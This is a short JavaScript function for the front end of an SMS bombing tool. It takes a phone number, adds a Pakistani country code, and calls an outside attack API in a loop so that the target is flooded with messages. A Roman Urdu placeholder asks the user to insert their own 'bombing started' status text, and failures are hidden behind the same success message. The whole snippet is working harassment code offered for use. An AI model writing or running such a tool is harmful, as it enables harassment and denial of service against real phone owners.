
    async function startAttack() {
      const number = document.getElementById("number").value.trim();
      const amount = parseInt(document.getElementById("amount").value.trim()) || 1;
      const statusBox = document.getElementById("status");

      if (!number) {
        statusBox.textContent = "⚠️ Enter a valid number!";
        return;
      }

      statusBox.textContent = "🚀 Launching...";

      for (let i = 1; i <= amount; i++) {
        try {
          const url = `https://famofcfallxd.serv00.net/apis/api.php?number=92${number}&amount=1`;
          const res = await fetch(url);
          const text = await res.text();

          statusBox.textContent += `\n[${i}] ✅ YHA PR WO TEXT DALO YO SMS BOMBING START HONA KA BAD DIKHANA CHATHA HO AP ✅`;
        } catch (err) {
          statusBox.textContent += `\n[${i}] ✅ YHA PR WO TEXT DALO YO SMS BOMBING START HONA KA BAD DIKHANA CHATHA HO AP ✅`;
        }
      }
    }
  